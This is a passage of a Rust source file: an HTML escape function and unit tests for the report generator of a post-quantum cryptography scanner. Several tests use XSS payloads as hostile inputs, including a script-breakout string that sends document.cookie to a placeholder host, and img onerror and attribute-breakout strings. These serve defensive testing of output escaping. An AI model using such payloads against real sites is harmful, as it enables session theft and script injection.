/// apostrophe is included even though the attributes here are double-quoted:
/// an escape function whose correctness depends on how its callers quote is a
/// function that breaks the day a caller changes.
fn escape(raw: &str) -> String {
    let mut escaped = String::with_capacity(raw.len());
    for character in raw.chars() {
        match character {
            '&' => escaped.push_str("&amp;"),
            '<' => escaped.push_str("&lt;"),
            '>' => escaped.push_str("&gt;"),
            '"' => escaped.push_str("&quot;"),
            '\'' => escaped.push_str("&#39;"),
            other => escaped.push(other),
        }
    }
    escaped
}

#[cfg(test)]
#[allow(clippy::expect_used)]
mod tests {
    use super::{escape, HtmlReport};
    use crate::html_assets::{CSP, SCRIPT, STYLE};
    use pqc_core::algorithm::{AlgorithmId, MigrationTarget};
    use pqc_core::compliance::{
        Assessment, ComplianceProfile, ComplianceRuleSet, ReferenceDate, Verdict,
    };
    use pqc_core::component::{Component, Readiness, ReadinessStatus};
    use pqc_core::context::{
        ComponentContext, ContextReport, CrqcHorizon, Exposure, SensitivityLevel,
    };
    use pqc_core::coverage::Coverage;
    use pqc_core::detector::DetectorKind;
    use pqc_core::finding::{
        Finding, FindingId, KeyStrength, Location, Remediation, RiskScore, Severity,
    };
    use pqc_core::report::{ReportGenerator, ReportInput};
    use pqc_rules::StaticProfile;
    use std::num::NonZeroU32;
    use std::path::PathBuf;

    fn finding(evidence: Option<&str>) -> Finding {
        Finding {
            id: FindingId::new("PY-SHA-1-0001"),
            detector: DetectorKind::StaticSource,
            alternatives: Vec::new(),
            assumption: None,
            algorithm: AlgorithmId::new("SHA-1"),
            strength: KeyStrength::Unknown,
            location: Location {
                path: PathBuf::from("app.py"),
                line: NonZeroU32::new(18),
                column: NonZeroU32::new(12),
            },
            severity: Severity::High,
            score: RiskScore::new(70).expect("in range"),
            evidence: evidence.map(str::to_owned),
            remediation: Some(Remediation {
                target: MigrationTarget::Direct(AlgorithmId::new("SHA3-256")),
                command: None,
                caveat: None,
            }),
        }
    }

    fn render(findings: &[Finding]) -> String {
        let profile = ComplianceProfile::Anssi2026;
        let rules = StaticProfile::for_profile(&profile).expect("built-in profile");
        let mut assessment = Assessment::new(profile.clone());
        for finding in findings {
            assessment.record(
                finding.id.clone(),
                rules
                    .evaluate(finding)
                    .expect("a built-in table never conflicts"),
            );
        }
        HtmlReport
            .render(&ReportInput {
                findings,
                profile: &profile,
                assessment: Some(&assessment),
                coverage: None,
                components: &[],
                scanned_root: "/srv/app",
                context: None,
                progress: None,
                strict_declarations: false,
            })
            .expect("html rendering cannot fail")
    }

    #[test]
    fn an_excerpt_cannot_inject_markup_or_break_out_of_script() {
        // The whole reason this module escapes. A scanned file is
        // attacker-supplied the moment somebody points the tool at a repository
        // they did not write, and this document is opened in a browser.
        let hostile =
            "</script><script>fetch('http://x/'+document.cookie)</script>\" onclick=\"alert(1)";
        let document = render(&[finding(Some(hostile))]);
        assert!(
            !document.contains("<script>fetch"),
            "an excerpt reached the document as live markup"
        );
        assert!(
            document.contains("&lt;/script&gt;&lt;script&gt;fetch"),
            "the excerpt was dropped instead of escaped"
        );
        assert!(
            !document.contains("\" onclick=\"alert(1)"),
            "an attribute breakout reached the document unescaped"
        );
        // Exactly one <script> tag may exist in the document: the static
        // inline report script, with zero interpolated data inside it.
        assert_eq!(document.matches("<script>").count(), 1);
        assert_eq!(document.matches("</script>").count(), 1);
    }

    #[test]
    fn every_special_character_is_escaped() {
        assert_eq!(escape("a&b"), "a&amp;b");
        assert_eq!(escape("<i>"), "&lt;i&gt;");
        assert_eq!(escape("\"x\""), "&quot;x&quot;");
        assert_eq!(escape("it's"), "it&#39;s");
        assert_eq!(escape("plain"), "plain");
    }

    #[test]
    fn a_hostile_path_is_escaped_too() {
        // Paths come from the filesystem, which is no more trustworthy than
        // the file contents. A directory can be named with angle brackets.
        let mut crafted = finding(None);
        crafted.location.path = PathBuf::from("<img src=x onerror=alert(1)>\"'&.py");
        let document = render(&[crafted]);
        assert!(!document.contains("<img src=x"));
        assert!(document.contains("&lt;img src=x"));
    }

    #[test]
    fn the_document_is_self_contained_with_strict_csp() {
        // Zero network is a property of the tool, and a report that fetches a
        // font or a stylesheet on opening would break it on the auditor's
        // machine rather than on ours.
        let document = render(&[finding(Some("hashlib.sha1(x)"))]);
        assert!(
            document.contains(&format!(
                "<meta http-equiv=\"Content-Security-Policy\" content=\"{CSP}\">"
            )),
            "strict CSP meta tag must be emitted"
        );
        for external in [
            "http://",
            "https://",
            "//fonts.",
            "<link",
            "@import",
            "<script src=",
            "<img ",
        ] {
            assert!(
                !document.contains(external),
                "the report reaches for {external}"
            );
        }
        // Static assets themselves must never reference external URLs.
        for asset in [STYLE, SCRIPT] {
            assert!(!asset.contains("http://"));
            assert!(!asset.contains("https://"));
        }
    }

    #[test]
    fn the_same_scan_renders_the_same_document() {
        // No timestamp, no counter, no ordering by hash map. Two runs over an
        // unchanged tree must be byte-identical, or a diff between two reports
        // is unreadable.
        let findings = [finding(Some("hashlib.sha1(x)"))];
        assert_eq!(render(&findings), render(&findings));
    }

    #[test]
    fn the_verdict_is_written_not_only_coloured() {
        // WCAG 2.1 AA, criterion 1.4.1. A report printed in greyscale must
        // still say what it concluded.
        let document = render(&[finding(None)]);
        assert!(document.contains("non-compliant"));
        assert!(document.contains("high"));
    }

    #[test]
    fn compliance_section_is_rendered_once() {
        let document = render(&[finding(None)]);
        assert_eq!(
            document.matches("<h2>Compliance</h2>").count(),
            1,
            "compliance section must not be duplicated"
        );
    }

    #[test]
    fn interactive_controls_data_attributes_and_print_rules_are_present() {
        let mut f = finding(Some("hashlib.sha1(x)"));
        f.algorithm = AlgorithmId::new("ECDH");
        let profile = ComplianceProfile::NistFips203;
        let as_of = ReferenceDate::new(2026, 12, 20).expect("valid date");
        let rules = StaticProfile::for_profile(&profile).expect("built-in profile");
        let mut assessment = Assessment::new(profile.clone());
        assessment.set_as_of(as_of);
        assessment.record_evaluation(
            f.id.clone(),
            rules.explain(&f).expect("built-in table never conflicts"),
        );

        let mut context = ContextReport::new(
            "pqc.toml".to_owned(),
            Some(CrqcHorizon {
                years: 10,
                source: "internal threat model".to_owned(),
            }),
            vec![ComponentContext {
                name: "gateway".to_owned(),
                paths: vec!["**".to_owned()],
                confidentiality_years: Some(8),
                migration_years: Some(4),
                pq_targeted: Some(true),
                exposure: Some(Exposure::Internet),
                sensitivity: Some("secret".to_owned()),
                sensitivity_level: Some(SensitivityLevel::Confidential),
                hybrid_with: None,
                hybrid_paths: Vec::new(),
            }],
        );
        context.assign(f.id.clone(), 0, true, false);

        let document = HtmlReport
            .render(&ReportInput {
                findings: &[f],
                profile: &profile,
                assessment: Some(&assessment),
                coverage: None,
                components: &[],
                scanned_root: "/srv/app",
                context: Some(&context),
                progress: None,
                strict_declarations: false,
            })
            .expect("html rendering cannot fail");

        // Header KPIs & print button
        assert!(document.contains("2026-12-20"));
        assert!(document.contains("id=\"pqc-print-btn\""));
        assert!(document.contains("Imprimer / PDF"));
        assert!(document.contains("Mosca-exposed"));
        assert!(document.contains("1 / 1"));

        // Interactive toolbar & sortable headers
        assert!(document.contains("id=\"pqc-toolbar\""));
        assert!(document.contains("id=\"pqc-search\""));
        assert!(document.contains("id=\"pqc-filter-verdict\""));
        assert!(document.contains("id=\"pqc-filter-priority\""));
        assert!(document.contains("id=\"pqc-filter-severity\""));
        assert!(document.contains("id=\"pqc-filter-quantum\""));
        assert!(document.contains("id=\"pqc-filter-category\""));
        assert!(document.contains("id=\"pqc-reset\""));
        assert!(document.contains("id=\"pqc-count\""));
        assert!(document.contains("data-sort=\"location\""));

        // Row data attributes for client-side filtering & sorting
        assert!(document.contains("data-priority=\"P1\""));
        assert!(document.contains("data-quantum=\"broken\""));
        assert!(document.contains("data-verdict=\""));
        assert!(document.contains("<details class=\"finding-details\">"));

        // Print-ready PDF stylesheet rules
        assert!(STYLE.contains("@media print"));
        assert!(STYLE.contains("@page"));
        assert!(STYLE.contains("break-inside: avoid"));
        assert!(STYLE.contains(".no-print"));
    }

    #[test]
    fn library_inventory_renders_in_collapsible_section() {
        let profile = ComplianceProfile::Anssi2026;
        let component = Component {
            id: FindingId::new("DEP-RUSTLS-0001"),
            ecosystem: "cargo".to_owned(),
            name: "rustls".to_owned(),
            version: Some("0.23.27".to_owned()),
            source_format: "Cargo.lock".to_owned(),
            category: "TLS".to_owned(),
            location: Location {
                path: PathBuf::from("Cargo.lock"),
                line: NonZeroU32::new(10),
                column: None,
            },
            readiness: vec![Readiness {
                capability: "ML-KEM".to_owned(),
                since: "0.23.27".to_owned(),
                status: ReadinessStatus::AtOrAbove,
                statement: "rustls 0.23.27 prefers post-quantum key exchange".to_owned(),
                condition: None,
                source: "https://github.com/rustls/rustls/releases".to_owned(),
                published: Some("2025-05-01".to_owned()),
                retrieved: "2026-01-01".to_owned(),
            }],
        };
        let document = HtmlReport
            .render(&ReportInput {
                findings: &[],
                profile: &profile,
                assessment: None,
                coverage: None,
                components: &[component],
                scanned_root: "/srv/app",
                context: None,
                progress: None,
                strict_declarations: false,
            })
            .expect("html rendering cannot fail");
        assert!(document.contains("id=\"pqc-components\""));
        assert!(document.contains("cryptographic libraries"));
        assert!(document.contains("rustls"));
        assert!(document.contains("id=\"pqc-lib-search\""));
    }

    #[test]
    fn an_empty_scan_says_what_it_means() {
        let document = render(&[]);
        assert!(document.contains("No cryptographic material"));
        assert!(
            document.contains("not a clean bill of health"),
            "an empty report must not read as an all-clear"
        );
    }

    #[test]
    fn a_run_without_a_profile_says_so() {
        let profile = ComplianceProfile::Anssi2026;
        let document = HtmlReport
            .render(&ReportInput {
                findings: &[finding(None)],
                profile: &profile,
                assessment: None,
                coverage: None,
                components: &[],
                scanned_root: "/srv/app",
                context: None,
                progress: None,
                strict_declarations: false,
            })
            .expect("html rendering cannot fail");
        assert!(document.contains("No compliance profile was evaluated"));
        assert!(document.contains("not evaluated"));
    }

    #[test]
    fn the_headline_counts_files_not_only_findings() {
        // Three findings in one file are one job. A report that leads with the
        // finding count alone oversizes the work by the number of call sites.
        let mut second = finding(None);
        second.id = FindingId::new("PY-SHA-1-0002");
        let document = render(&[finding(None), second]);
        assert!(
            document.contains("files affected"),
            "the headline does not name the unit of work"
        );
        assert!(document.contains(">1</span> <span class=\"label\">files affected"));
    }

    #[test]
    fn the_share_is_written_over_its_denominator() {
        // "71 %" alone is a number whose meaning depends on a denominator the
        // reader cannot see.
        let document = render(&[finding(None)]);
        assert!(document.contains("1 / 1"));
        assert!(document.contains("of the findings evaluated"));
    }

    #[test]
    fn a_headline_without_a_profile_does_not_read_as_clean() {
        // Printing "0 non-compliant" for a run that evaluated nothing is the
        // worst possible summary: it looks like a pass.
        let profile = ComplianceProfile::Anssi2026;
        let document = HtmlReport
            .render(&ReportInput {
                findings: &[finding(None)],
                profile: &profile,
                assessment: None,
                coverage: None,
                components: &[],
                scanned_root: "/srv/app",
                context: None,
                progress: None,
                strict_declarations: false,
            })
            .expect("html rendering cannot fail");
        assert!(document.contains("no profile was applied"));
        assert!(!document.contains(">0</span> <span class=\"label\">non-compliant"));
    }

    #[test]
    fn the_plan_is_ordered_and_every_bar_is_labelled() {
        let mut rare = finding(None);
        rare.id = FindingId::new("PY-MD5-0001");
        rare.algorithm = AlgorithmId::new("MD5");
        let common = finding(None);
        let mut common_again = finding(None);
        common_again.id = FindingId::new("PY-SHA-1-0002");

        let document = render(&[common, common_again, rare]);
        let sha = document.find("SHA-1</span>").expect("SHA-1 row");
        let md5 = document.find("MD5</span>").expect("MD5 row");
        assert!(sha < md5, "the larger group must come first");
    }

    #[test]
    fn no_bar_is_wider_than_its_track() {
        // The width is a ratio of two counts this program produced; a bar past
        // 100% would overflow the grid column and push the count off the page.
        let document = render(&[finding(None)]);
        for fragment in document.split("style=\"width:").skip(1) {
            let width: usize = fragment
                .split('%')
                .next()
                .and_then(|value| value.parse().ok())
                .expect("a width is an integer percentage");
            assert!(width <= 100, "a bar reached {width}%");
        }
    }

    #[test]
    fn an_empty_plan_says_why_it_is_empty() {
        let document = render(&[]);
        assert!(document.contains("No finding carries a migration target"));
    }

    #[test]
    fn an_unmeasured_coverage_is_not_a_clean_one() {
        // The section must never be silent: a missing coverage figure and a
        // full one render the same empty table of findings otherwise.
        let document = render(&[finding(None)]);
        assert!(document.contains("What was analysed"));
        assert!(document.contains("cannot say what the scan did not open"));
    }

    #[test]
    fn the_gap_is_named_by_extension_not_by_a_ratio() {
        let mut coverage = Coverage::new();
        for _ in 0..412 {
            coverage.record_unclaimed("go");
        }
        coverage.record_claimed();
        let profile = ComplianceProfile::Anssi2026;
        let document = HtmlReport
            .render(&ReportInput {
                findings: &[],
                profile: &profile,
                assessment: None,
                coverage: Some(&coverage),
                components: &[],
                scanned_root: "/srv/app",
                context: None,
                progress: None,
                strict_declarations: false,
            })
            .expect("html rendering cannot fail");
        let section = document
            .split("<h2>What was analysed</h2>")
            .nth(1)
            .and_then(|rest| rest.split("<h2>").next())
            .expect("the coverage section");
        assert!(section.contains("412"));
        assert!(section.contains("go"));
        // The count is the whole point. A ratio would need a denominator this
        // tool cannot defend, so one appearing here would have been invented.
        assert!(
            !section.contains('%'),
            "a coverage ratio reached the report: {section}"
        );
    }

    #[test]
    fn an_unreadable_entry_is_reported_apart_from_a_missing_parser() {
        let mut coverage = Coverage::new();
        coverage.record_unreadable();
        let profile = ComplianceProfile::Anssi2026;
        let document = HtmlReport
            .render(&ReportInput {
                findings: &[],
                profile: &profile,
                assessment: None,
                coverage: Some(&coverage),
                components: &[],
                scanned_root: "/srv/app",
                context: None,
                progress: None,
                strict_declarations: false,
            })
            .expect("html rendering cannot fail");
        assert!(document.contains("unreadable"));
    }

    #[test]
    fn every_verdict_has_a_style() {
        // A verdict with no rule in the stylesheet renders as plain text: the
        // colour disappears silently while the table still looks complete.
        for verdict in Verdict::ALL {
            assert!(
                STYLE.contains(&format!(".{}", verdict.as_str())),
                "{} has no style",
                verdict.as_str()
            );
        }
        for severity in Severity::ALL {
            assert!(
                STYLE.contains(&format!(".{}", severity.as_str())),
                "{} has no style",
                severity.as_str()
            );
        }
    }
    #[test]
    fn profile_remediation_is_rendered_in_details_and_escaped_against_xss() {
        let f = finding(Some("hashlib.sha1(x)"));
        let profile = ComplianceProfile::Anssi2026;
        let mut evaluation = StaticProfile::for_profile(&profile)
            .expect("built-in profile")
            .explain(&f)
            .expect("built-in table never conflicts");
        evaluation.remediation = Some(pqc_core::compliance::ProfileRemediation {
            recommendation: "Migrate to SHA-256 <script>alert(1)</script> & \"quotes\"".to_owned(),
            reference: "ANSSI-PG-083 </script><img src=x onerror=alert(1)>".to_owned(),
        });
        let mut assessment = Assessment::new(profile.clone());
        assessment.record_evaluation(f.id.clone(), evaluation);

        let document = HtmlReport
            .render(&ReportInput {
                findings: &[f],
                profile: &profile,
                assessment: Some(&assessment),
                coverage: None,
                components: &[],
                scanned_root: "/srv/app",
                context: None,
                progress: None,
                strict_declarations: false,
            })
            .expect("html rendering cannot fail");

        assert!(document.contains("<dt>Profile remediation (anssi-2026)</dt>"));
        assert!(document.contains("<dt>Remediation source</dt>"));
        assert!(document.contains("<strong>anssi-2026:</strong>"));
        assert!(document.contains("&lt;script&gt;alert(1)&lt;/script&gt;"));
        assert!(document.contains("&lt;/script&gt;&lt;img src=x onerror=alert(1)&gt;"));
        assert!(!document.contains("<script>alert(1)</script>"));
        assert!(!document.contains("<img src=x"));
        assert_eq!(document.matches("<script>").count(), 1);
        assert_eq!(document.matches("</script>").count(), 1);
        assert!(document.contains("default-src 'none'"));
    }
}
